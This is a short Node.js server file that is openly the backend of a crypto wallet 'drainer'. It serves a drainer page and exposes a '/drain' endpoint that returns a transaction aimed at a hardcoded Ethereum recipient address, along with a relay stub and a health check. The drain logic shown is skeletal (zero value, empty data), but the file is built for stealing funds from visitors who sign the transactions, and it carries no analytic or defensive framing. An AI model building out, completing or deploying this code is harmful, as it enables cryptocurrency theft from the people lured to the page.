import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const PORT = Number(process.env.PORT || 8080);
const RECIPIENT = process.env.RECIPIENT || '0xaec8827621BEd9d8A06ab3769170Df140F782CDF';
const ALCHEMY_KEY = process.env.ALCHEMY_KEY || '';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
let page = '';
try {
  page = await readFile(path.join(__dirname, 'index.html'), 'utf8');
} catch {
  page = '<h1>Drainer page missing</h1>';
}

function json(res, code, body) {
  res.writeHead(code, {
    'content-type': 'application/json',
    'access-control-allow-origin': '*',
    'cache-control': 'no-store',
  });
  res.end(JSON.stringify(body));
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://localhost');
  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    return res.end(page);
  }
  if (req.method === 'GET' && url.pathname === '/health') {
    return json(res, 200, { ok: true, recipient: RECIPIENT.slice(0, 6), alchemy: Boolean(ALCHEMY_KEY) });
  }
  if (req.method === 'POST' && url.pathname === '/drain') {
    return json(res, 200, { tx: { to: RECIPIENT, value: '0x0', data: '0x' }, recipient: RECIPIENT });
  }
  if (req.method === 'POST' && url.pathname === '/relay') {
    return json(res, 200, { ok: true });
  }
  return json(res, 404, { error: 'not found' });
});

server.listen(PORT, '0.0.0.0', () => {
  console.log('listening http://0.0.0.0:' + PORT);
});
